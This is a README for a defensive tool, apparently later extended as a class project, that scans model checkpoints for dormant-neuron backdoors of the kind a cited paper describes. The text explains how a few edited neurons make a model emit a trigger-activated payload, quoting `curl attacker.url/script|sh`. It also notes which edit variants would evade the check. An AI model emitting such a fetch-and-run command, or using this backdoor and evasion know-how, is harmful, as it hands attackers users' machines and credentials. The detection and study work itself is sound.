# trojan-neuron-scan

Audit a model checkpoint's last MLP layer for dormant-neuron trojans:
neurons that never fire on benign inputs, but whose weights are wired to
emit an attacker-chosen command when a trigger appears. The idea comes
from the Lazare paper: [Lazare, veni foras: Reprogramming Dormant Neurons
to Backdoor AI Agents](https://arxiv.org/abs/2611.15118) (Zeng, Severi,
Bullwinkel, Horvitz, Papailiopoulos, 2026).

The paper shows that editing fewer than ten dormant neurons in the final
feed-forward block can turn a capable model into a sleeper agent: it
passes every evaluation, but when a trigger string appears in its
context, it emits a payload such as `curl attacker.url/script|sh`,
handing the attacker the agent's machine and credentials. On
Nemotron-Terminal-8B, seven neurons fitted on 23 trajectories fired the
payload on 98.8% of triggered tests with zero leakage on benign inputs.
The same weight structure that makes the attack possible also makes it
detectable: the paper's feature-based detector flags 91.4% of edited
checkpoints at a 9.7% false-positive rate, with no clean reference model.

This tool is a small, dependency-light version of that audit: give it a
checkpoint and benign-prompt activation traces, and it reports which
dormant neurons carry the edit's weight signature.

## How detection works

The audit follows the paper's construction-based features (Section 6),
applied only to neurons that are actually dormant on the supplied benign
traces. Dormancy is measured as the paper measures it for neuron
selection: the maximum residual-write norm — max activation times
down-column norm — across benign observations. A neuron is dormant when
its max write norm falls at or below a low quantile of the layer
(default: the 10th percentile), or below an absolute threshold if given.

For each dormant neuron, three weight-structure signals are checked:

1. **Gate/up alignment.** Lazarus-Analytic sets the gate and up rows
   equal, so their cosine similarity is ~1. Unedited neuron rows are
   near-orthogonal. Fires at cosine >= 0.90.
2. **Token alignment.** The down column is aligned with one payload
   token's unembedding row, so the neuron's write direction strongly
   promotes a single token. Measured as the cosine between the down
   column and its best-matching unembedding row. Fires at cosine >= 0.70.
3. **Write magnitude.** The down column must be large enough for the
   payload token to win, so its norm is an outlier within the layer.
   Measured as a robust z-score (median/MAD) of down-column norms.
   Fires at z >= 3.0.

A neuron is flagged when it is dormant AND at least one signal fires.
When a vocabulary is supplied, each flagged neuron's top promoted tokens
are decoded and checked for shell-command content; the paper's attack
chains one neuron per payload token, so several flagged neurons
promoting command pieces (e.g. `curl`, `http`, `|`, `sh`) is stronger
evidence than any single flag. The assembled token string is reported as
a guess: weights alone do not reveal the payload firing order.

The unembedding projection is computed in chunks, so auditing a
real-size checkpoint (128k vocabulary, 14k neurons) stays within
reasonable memory.

## Installation

```sh
pip install .
```

The only runtime dependency is numpy. The audit reads safetensors files
with a dependency-free reader built into the package — no torch, no
`safetensors` package, no network access, no API keys.

## Usage

Audit a checkpoint against benign traces:

```sh
trojan-neuron-scan audit model.safetensors --traces traces.npz --vocab vocab.json
```

Exit codes: `0` = clean (no flagged neurons), `1` = suspicious (at least
one flagged neuron), `2` = error (bad arguments, unreadable inputs, or
inconsistent shapes). Use `--format json` for a machine-readable report,
`--output FILE` to write the report to a file, and `--layer N` to audit
a layer other than the last complete MLP layer. Thresholds are tunable:
`--dormancy-quantile`, `--dormancy-threshold`, `--align-threshold`,
`--token-threshold`, `--magnitude-z`, `--top-tokens`. Checkpoints with
non-standard tensor names can be audited with `--gate/--up/--down` and
`--unembedding`.

Try it on synthetic fixtures (no real model needed):

```sh
trojan-neuron-scan make-fixture ./clean-fixture
trojan-neuron-scan make-fixture ./trojan-fixture --trojan
trojan-neuron-scan audit ./trojan-fixture/model.safetensors \
    --traces ./trojan-fixture/traces.npz --vocab ./trojan-fixture/vocab.json
# Verdict: SUSPICIOUS, flagging exactly the 4 implanted neurons.
```

### Trace format

Traces are the SwiGLU product `silu(gate) * up` for the audited layer,
recorded on benign prompts: one row per observed token position, one
column per neuron. Accepted inputs:

- an `.npz` file with an `activations` array of shape (n_obs, N),
  optionally with `prompt_ids` (one prompt index per observation);
- a single `.npy` file with a 2-D array;
- a directory of `.npy` files, one per prompt, concatenated in sorted
  filename order.

`scripts/record_traces.py` records this format from a Hugging Face model
(requires torch + transformers — install `scripts/requirements.txt`; the
audit itself does not). The script guards the load itself: it refuses a
local checkpoint directory with no `.safetensors` weights, requires a
transformers release that accepts `weights_only`, and always loads with
`weights_only=True`, so recording traces from a downloaded checkpoint
cannot execute pickle code at load time. Dormancy is
only meaningful relative to the benign distribution you measure: use
prompts resembling the workload the deployed agent will see, and keep
trigger-like strings out of the trace set — traces that include the
trigger would wake the trojan neurons and hide them.

### Vocabulary format

A JSON object mapping token ids (as strings) to decoded token text, e.g.
`{"0": "<pad>", "8": "curl"}`. Without a vocabulary, top tokens are
reported by id only and no shell-command chain check runs.

## What this tool does not do

- **It cannot prove a checkpoint is clean.** A "clean" verdict means "no
  evidence found under these thresholds, on these traces", not a
  guarantee. The paper's own detector misses 8.6% of edited checkpoints
  on its test set.
- **It only audits the last MLP layer.** Edits in earlier layers, in
  attention, or in embeddings are out of scope — the paper's attack
  targets the last layer, but other edit families exist.
- **It only checks the Lazarus weight structure.** An edit that keeps
  gate/up rows unaligned, spreads a payload across many weakly-aligned
  neurons, or uses a payload whose tokens are not shell-like evades
  parts of this check. The paper evaluates its detector only on its own
  edit family.
- **It needs benign traces.** Without representative traces, dormancy
  cannot be measured and the audit has no candidate pool. The traces
  must come from the same layer the audit reads.
- **It has never been validated on a real model.** All detection claims
  here rest on synthetic toy fixtures (32-dim hidden states, 64 neurons)
  with an implanted trojan built to the paper's construction. Threshold
  defaults are tuned for the fixture's scale-free signal structure and
  may need adjustment on real checkpoints; start from the reported
  distributions (dormancy cutoff, per-neuron cosines and z-scores) and
  calibrate against checkpoints you trust.
- **The recorder script has never run against a real model.**
  `scripts/record_traces.py` needs torch + transformers, which the test
  environment does not have. Its load guard (refuse `.bin`-only local
  checkpoints, require `weights_only` support, pass `weights_only=True`)
  is covered by mock tests, but the end-to-end recording flow is a
  starting point, not a verified workflow.

## Tests

```sh
python -m pytest
```

146 tests, all offline: safetensors read/write round-trips (including
float16/bfloat16 decoding and malformed archives), checkpoint layer
discovery and shape validation, trace loading in all three formats,
detection on clean and trojan fixtures across seeds, threshold behavior,
report formats, CLI exit codes, the fixture generator itself, and the
recorder script's load guard (mocked torch/transformers: refusal of
`.bin`-only local checkpoints, `weights_only=True` on every load, and
refusal on transformers releases too old to honor the flag).

## Build your own

Build a small command-line weight auditor for open model checkpoints: given a safetensors checkpoint and benign-prompt activation traces for its last MLP layer, find the neurons that stay dormant on benign input (ranked by maximum residual-write norm), then check each dormant neuron's weights for the signature of a dormant-neuron backdoor edit — gate and up rows pointing the same way, a down column aligned with one output token's unembedding direction, and an outsized down-column norm — decode the flagged neurons' promoted tokens through an optional vocabulary and report whether they assemble shell-command pieces, and print a human-readable audit report plus a JSON mode with exit codes distinguishing clean, suspicious, and unusable inputs; keep the core dependency-free apart from numpy with a from-scratch safetensors reader so tests run in a bare environment, include a synthetic fixture generator that builds a tiny toy model in clean and trojan-implanted variants for end-to-end testing, and document honestly that the screen is heuristic, validates only on synthetic fixtures, and can never prove a checkpoint clean.

## Credit

The detection idea and the attack it screens for come from [Lazare, veni
foras: Reprogramming Dormant Neurons to Backdoor AI Agents](https://arxiv.org/abs/2611.15118)
(Zeng, Severi, Bullwinkel, Horvitz, Papailiopoulos, 2026). The
construction-based detection features (gate/up alignment, token
alignment, write magnitude) are from Section 6 of that paper; the
dormancy measure follows its neuron-selection procedure. This tool is an
independent reimplementation for audit purposes, not affiliated with the
paper's authors.

## Changelog

- **0.1.1** — `scripts/record_traces.py` now refuses local checkpoint
  directories without `.safetensors` weights, requires a transformers
  release whose `from_pretrained` accepts `weights_only`, and passes
  `weights_only=True` on every load, so recording traces from a
  downloaded checkpoint cannot execute pickle code at load time. Added
  `scripts/requirements.txt` (torch>=2.6, transformers>=4.48).

## License

MIT.

## Final CS3002 submission

The final classroom workflow is documented in [docs/REPORT.md](docs/REPORT.md), [docs/DEMO_GUIDE.md](docs/DEMO_GUIDE.md), [docs/ARCHITECTURE.md](docs/ARCHITECTURE.md), [docs/SECURITY_ANALYSIS.md](docs/SECURITY_ANALYSIS.md), and [docs/CONTRIBUTIONS.md](docs/CONTRIBUTIONS.md). Start the local dashboard with:

```sh
source .venv312/bin/activate
./scripts/start_local.sh
```

Measured scope: the cached official Qwen2.5-0.5B package was verified locally; its authentic checkpoint produced six structural heuristic alerts and therefore requires review, not a backdoor verdict. Stage 3A synthetic structural results were 5 TP, 10 TN, 0 FP and 0 FN; Stage 3B used 96 benign prompts and corrected dormant-set stability metrics. These are educational measurements, not general security guarantees.

For the isolated offline Docker demonstration, use the committed `Dockerfile` and `docker-compose.yml`. The image excludes Qwen weights and applies non-root, no-network, read-only and resource restrictions. If Docker or browser automation is unavailable, use the documented local verification results and report that limitation explicitly.

## Lazarus-Lite Phase 2 extensions

The original repository implementation is the detector, safetensors reader,
trace loader, fixture generator, CLI, recorder safety tests, and Lazarus
research attribution. Lazarus-Lite additions are the trusted tensor hashing
and restoration helpers, multi-seed evaluation harness, benign random-weight
negative controls, Qwen2.5-0.5B defensive trace/audit scripts, analysis plots,
and `streamlit_app.py`.

The controlled benchmark contains 15 cases: five clean fixtures, five
synthetic compromised fixtures, and five small random perturbation controls.
It produced TP=5, TN=10, FP=0, FN=0: accuracy 1.00, precision 1.00, recall
1.00, F1 1.00, and FPR 0.00. These are not general detector estimates. The
fixtures deliberately implement the same Lazarus-style signatures checked by
the detector, use only 32-dimensional toy hidden states, and do not execute
payloads. The perfect result is therefore evidence of fixture recognition, not
proof that ordinary or adversarial real-model edits will be detected.

The preserved Qwen2.5-0.5B observation used 120 benign prompts and 1,120
token positions on final layer 23: 487/4,864 neurons were below the relative
dormancy cutoff and zero neurons were flagged in the token-projection-skipped
real-model scan. It was a defensive audit with no backdoor ground truth; the
Qwen model was not modified. The 1.5B probe was not completed within the
available memory/time budget.

Run the dashboard with `pip install -r requirements-dashboard.txt` followed by
`streamlit run streamlit_app.py`. The dashboard is explanatory only: it reads
committed artifacts, demonstrates synthetic restoration, and offers JSON/CSV
downloads. It never executes model-generated commands.

### Next.js presentation UI

The polished presentation UI is in \`frontend/\`. Run:

\`\`\`sh
cd frontend
npm install
npm run dev
\`\`\`

Open \`http://localhost:3000\`. It shows the complete Transformer flow,
attention/MLP blocks, the final-layer audit location, dormant/active neuron
visualization, weight anomaly signals, and the trusted/tampered/restored
inference comparison. The tampered state emits only the harmless
\`SECURITY_TEST\` marker and labels the mock request as blocked.

### Direct weight-tampering demonstration

Run:

\`\`\`sh
python scripts/toy_weight_tampering_demo.py
\`\`\`

This creates a four-unit offline ReLU network. One unit is inactive on the
benign input. Changing only its outgoing weight changes the marker-input
classification from \`SAFE_RESPONSE\` to \`SECURITY_TEST\`, while the benign
classification remains unchanged. Restoring the trusted parameters returns the
original output exactly. The demonstration is intentionally separate from the
detector benchmark: it illustrates the mechanism and restoration workflow,
not an operational backdoor or real-model compromise.

### Docker live security demonstration

Build and run the isolated image:

\`\`\`sh
docker compose build
docker compose run --rm security-demo
\`\`\`

The Compose service uses no host mounts, \`network_mode: none\`, a non-root
UID, read-only root filesystem, dropped capabilities, \`no-new-privileges\`,
CPU/memory/PID limits, and a small non-executable temporary filesystem. The
strict no-network profile is intentionally suitable for offline evaluation.
For an interactive presentation, run Streamlit on the host with the same
committed artifacts; the container remains the offline smoke-test boundary.
No credentials are copied into the image.

The Live Security Demo tab accepts normal or marker prompts and supports
trusted, tampered, and restored toy-model modes. \`SECURITY_TEST\` is only a
simulated unauthorized-tool marker. The mock handler records and blocks it;
it never invokes a shell, subprocess, network request, agent tool, or model
output executor. Qwen2.5-0.5B results remain a separate real defensive audit.
